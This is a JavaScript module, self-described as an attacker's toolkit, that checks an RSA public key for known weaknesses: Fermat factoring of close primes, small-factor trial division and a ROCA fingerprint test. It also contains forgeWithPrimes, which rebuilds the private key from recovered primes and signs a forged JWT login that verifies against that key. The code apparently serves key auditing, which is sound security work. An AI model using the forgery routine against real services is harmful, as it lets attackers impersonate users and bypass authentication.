// The attacker's toolkit for a public key. Big-number maths only, no I/O.
// Everything here works from the public key alone. A private key is never asked for.
import { createPrivateKey, createPublicKey, createSign, createVerify } from 'node:crypto';

export const bytesToBig = buffer => buffer.length ? BigInt('0x' + buffer.toString('hex')) : 0n;
export const b64uToBig = text => bytesToBig(Buffer.from(text, 'base64url'));
const toB64u = big => { let hex = big.toString(16); if (hex.length % 2) hex = '0' + hex; return Buffer.from(hex, 'hex').toString('base64url'); };

// Integer square root for big numbers.
export function isqrt(n) {
  if (n < 2n) return n;
  let x = 1n << ((BigInt(n.toString(2).length) + 1n) / 2n);
  for (;;) { const y = (x + n / x) >> 1n; if (y >= x) return x; x = y; }
}

function egcd(a, b) { if (b === 0n) return [a, 1n, 0n]; const [g, x, y] = egcd(b, a % b); return [g, y, x - (a / b) * y]; }
export function modinv(a, m) { const [g, x] = egcd(((a % m) + m) % m, m); if (g !== 1n) return null; return ((x % m) + m) % m; }

// Fermat's method. It factors a modulus whose two primes are close together,
// which happens when primes are generated badly. `rounds` keeps it quick: a few
// hundred steps reach primes that share their top half of bits.
export function fermat(n, rounds = 2000) {
  if (n <= 1n || n % 2n === 0n) return null;
  let a = isqrt(n);
  if (a * a < n) a += 1n;
  for (let i = 0; i < rounds; i++, a += 1n) {
    const b2 = a * a - n, b = isqrt(b2);
    if (b * b === b2) { const p = a + b, q = a - b; if (q > 1n && p * q === n) return [p, q]; }
  }
  return null;
}

// Trial division by small primes, for a modulus with a tiny factor.
const smallPrimes = (() => { const list = [], sieve = new Uint8Array(100000); for (let i = 2; i < sieve.length; i++) if (!sieve[i]) { list.push(BigInt(i)); for (let j = i * i; j < sieve.length; j += i) sieve[j] = 1; } return list; })();
export function smallFactor(n) {
  for (const p of smallPrimes) { if (p * p > n) break; if (n % p === 0n) return [p, n / p]; }
  return null;
}

// ROCA (CVE-2017-15361): keys made by a flaw in Infineon's library carry a
// fingerprint in the modulus, and can be factored. This is the fast public test.
// Relations table from https://github.com/crocs-muni/roca (pull/40).
const rocaTests = [[2, 11], [6, 13], [8, 17], [9, 19], [3, 37], [26, 53], [20, 61], [35, 71], [24, 73], [13, 79], [6, 97], [51, 103], [53, 107], [54, 109], [42, 127], [50, 151], [78, 157]].map(([r, prime]) => {
  const p = BigInt(prime), fingerprints = new Set();
  for (let j = 0n; j < p; j++) { let x = 1n, e = BigInt(r), base = j; while (e > 0n) { if (e & 1n) x = x * base % p; base = base * base % p; e >>= 1n; } if (x === 1n) fingerprints.add(j); }
  return { prime: p, fingerprints };
});
export function looksLikeRoca(n) {
  for (const { prime, fingerprints } of rocaTests) if (!fingerprints.has(n % prime)) return false;
  return true;
}

// Given two primes of an RSA key and its public exponent, rebuild the private
// key and sign a forged login with it. The forged login then verifies against
// the very public key that was handed in. This is the proof that the key is broken.
export function forgeWithPrimes({ n, e }, primes, claims) {
  const [a, b] = primes, p = a > b ? a : b, q = a > b ? b : a;
  const d = modinv(e, (p - 1n) * (q - 1n));
  if (d === null) return null;
  const jwk = { kty: 'RSA', n: toB64u(n), e: toB64u(e), d: toB64u(d), p: toB64u(p), q: toB64u(q), dp: toB64u(d % (p - 1n)), dq: toB64u(d % (q - 1n)), qi: toB64u(modinv(q, p)) };
  let signer;
  try { signer = createPrivateKey({ key: jwk, format: 'jwk' }); } catch { return null; }
  const header = Buffer.from(JSON.stringify({ alg: 'RS256', typ: 'JWT' })).toString('base64url');
  const body = Buffer.from(JSON.stringify(claims)).toString('base64url');
  const signature = createSign('RSA-SHA256').update(header + '.' + body).sign(signer).toString('base64url');
  const token = header + '.' + body + '.' + signature;
  // Only return it if it really verifies against the public key.
  const verifier = createPublicKey({ key: { kty: 'RSA', n: jwk.n, e: jwk.e }, format: 'jwk' });
  if (!createVerify('RSA-SHA256').update(header + '.' + body).verify(verifier, Buffer.from(signature, 'base64url'))) return null;
  return token;
}
